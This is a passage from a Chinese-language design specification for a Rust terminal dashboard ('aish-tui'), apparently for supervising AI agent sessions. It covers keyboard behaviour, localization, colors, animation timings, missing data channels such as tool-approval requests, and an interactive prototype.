- Tab 进入 CHAT 时，如果没有所选卡，就选最早的未决卡，并关闭自由滚动，让它进入视野。
- 动作键在不适用的位置只显示短暂提示，提示不写入对话。
- 键位行与 `?` 帮助浮层的文案不是硬编码：它们从 `shell.board.*` 读当前语言（`crates/aish-tui/src/text.rs`），
  六种内置语言都有对应条目，缺失时回落到 en-US。每一条都被 `text::tests` 约束在 100 列（面板最小宽度）
  的预算内——译文超宽会在窄屏被截断成半条键位，读起来就是一个「不存在的键」。回执行（停止/恢复/删除
  成功或失败）由 shell 侧用同一命名空间的模板输出，因此 CHAT 与面板键位行不会各说一种语言。
- 切换焦点会取消待确认的停止、删除和排期取消。
- SIDE 的选中项按 id 锚定。条目消失时，选中移到同段相邻条目；该段为空时，移到下一个非空段。
- 按键反馈短暂显示在 CHAT 标题，不写入对话。已有对话由 supervisor 快照提供，不再由面板重复回显。
- 反馈与离底导航可以同帧并存：反馈（或阶段句子、未决提示）在左，导航在右，互不覆盖（§2.3）。反馈过期后导航仍在，直到窗口贴回最新一行。
- 选中一张不在视野内的审批卡时（`[`/`]` 或新卡到达），面板先把它滚进视野，再在标题提示 `这张审批卡不在视野内，已为你滚动到它；确认后按 y/n`；这样第一次 `y`/`n` 不会像「没反应」。
- 详情浮层显示审批卡、排期、自动裁决和监视项的完整信息。`Esc`、`Enter`、`?` 关闭浮层。Agent Hub 覆盖看板，提供名册、检视器和实时输出详情，`Esc` 逐层返回并保留 SIDE 选择。

## 4. 配色

沿用 `render.rs` `Palette` 的 12 个前景色，另外新增两个背景色：`surface (0x1c,0x22,0x2e)` 和 `surface_warn (0x2e,0x26,0x16)`。

| 语义 | 色 | 只用于 |
|---|---|---|
| 需要你 | Warn | CHAT 中未决审批卡、标题栏 ▲、HIGH 标记 |
| 失败或越界 | Error | ✗、越界的 WATCH 行、被拒的 AUTO 项 |
| 运行中、焦点 | Accent | spinner、▶、进度条、焦点段边框 |
| 完成、健康 | Ok | ✓、正常的 WATCH 点 |
| 会话与后端 | Violet | `s1 aish` 这类会话标识 |
| supervisor 自身 | Cyan | `sup` 发言人、标题栏状态 |
| 用户 | Bright 加粗 | `you` 发言人 |
| 边框、分隔线 | Chrome | 焦点段边框改为 Accent |

设置了 `NO_COLOR` 时去掉所有颜色，选中项改为加粗加 `▌`，需要你处理的条目靠 `◆`/`▲` 字形区分。

## 5. 动效

全部在新文件 `crates/aish-tui/src/motion.rs` 实现，是 `now` 的纯函数，只改已画好单元格的 fg/bg/字形，不改布局。seed = 条目 id 的 blake3 首字节，用来错开相位。

| 效果 | 落点 | 参数 |
|---|---|---|
| supervisor 思考 | 标题栏字形 + `thinking` 文字 | 盲文 `⣾⣽⣻⢿⡿⣟⣯⣷` 80ms/帧；文字上一条半宽 3 格的扫光，18 格/s，fg = mix(cyan, bright, 0.9·a) |
| 工具调用 | SESSIONS 第 ② 行 | 新调用从右侧滑入（3 帧，40ms/帧）；运行中的调用用 `⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏` 100ms/帧；完成时字形闪成 ✓/✗，0.3s 内从 accent_bright 衰减到 Ok/Error；同一行最多 3 次调用，旧的向左挤出 |
| 任务衔接 | AGENDA 中 ✓ 项到其后继项之间 | 前驱完成时，后继行左侧画 `╰→`，用 0.8s 从 Chrome 扫成 Ok；后继的 `○` 变成 `▶` 时整行底色闪一次 accent_bright，强度 0.35·e^(−t/0.4)，2.4s 后停止 |
| 会话接力 | SESSIONS 中旧会话行 → 新会话行 | 旧行上下文条从右往左清空（0.6s）；随后新行从顶部插入，到场闪光同上；CHAT 写 `sup → s1 上下文 72%，交接给 s4` |
| 进度条 | AGENDA 运行中项 | 8 格 `━` 加尾端 `╸`，没有真实进度，是一个宽 3 格、2s 往返一次的游标；完成时整条瞬间填满再淡出 |
| 需要你 | 未决审批卡左侧 `▌`、标题栏 `▲`、CHAT 标题 `▲ 有待你审批`（只重染该段实际列，不碰右侧导航） | 呼吸：fg = mix(warn·0.45, warn, 0.5+0.5·sin(2πt/1.6s)) |
| 新到审批 | CHAT 中新卡 | 在时间线底部插入，3 行底色依次亮起（各隔 60ms，衰减 τ=0.5s），然后进入呼吸 |
| 自动决策 | AUTO 新条目 | 从段顶推入，旧条目下移一行；✓/✗ 字形 0.3s 余辉 |
| 上下文条 | 标题栏、SESSIONS | 数值变化时 0.5s 缓动到新值；≥ 70% 变成 Warn 色并慢速呼吸（2.4s 周期） |
| WATCH 趋势线 | 每行 | 每次采样时整条左移一格，新点亮 0.4s；越界时整行底色变 surface_warn 并呼吸 |
| 新 CHAT 消息 | CHAT 底部 | 逐字打出，60 字/s，最多持续 0.8s，超长消息直接整段显示 |

帧调度：`Motion::next_frame(now) -> Option<Duration>` 取所有活跃效果中最小的帧间隔。没有活跃效果时返回 `None`，主循环回到 200ms 输入轮询 + 500ms 慢 tick，空闲时 CPU 接近零。`AISH_TUI_MOTION=0`、设置了 `NO_COLOR` 或在测试中时，Motion 完全关闭。

## 6. 数据缺口（实现前必须补）

| 缺口 | 现状 | 需要 |
|---|---|---|
| 审批通道 | 在 `aish-supervisor` 和 `aish-supervisor-exec` 中搜 `Approval\|approve` 结果为零 | worker 在执行带风险的工具前，向 supervisor 发 `Request::Decide{session, tool, args_summary, risk}`；supervisor 按 §1.1 回复 allow/deny |
| 工具调用事件 | 面板只能看到输出行 | worker 上报 `ToolStarted{session, name, args_summary}` / `ToolFinished{ok}`，只包含名称和摘要 |
| 会话上下文占比 | 没有上报 | worker 每轮上报 `ctx_pct`，来自 `aish-context` |
| 结果卡 | `Report.summary` 是一行 | 结构化 `ResultCard{did, artifacts, open_questions}` |
| 监视项 | 已实现（`watch.rs` + `aish-cli/src/supervisor_watch.rs`）：封闭 kind 集合、8 点历史、`origin` 三态、越界跨越上报、批准才生效、持久化到 `store.rs`；`supervisor.watch` 段可增删改默认项（增量语义，见 `CONFIGURATION.md`） | 无（命令探测被明确排除，见 §1.3） |
| supervisor 对话 | 现在的 `/delegate` 不是对话 | supervisor 总 AI 回合：输入为对话摘要 + 议程 + 监视 + 结果卡，输出为回复文本加结构化动作（派发、规划、提议监视） |

## 7. 原型

`/tmp/aish-board-preview.py` 是可交互的原型，使用假数据，但布局、配色和动效参数与本文一致，用于在实现前确认观感：`python3 /tmp/aish-board-preview.py`。
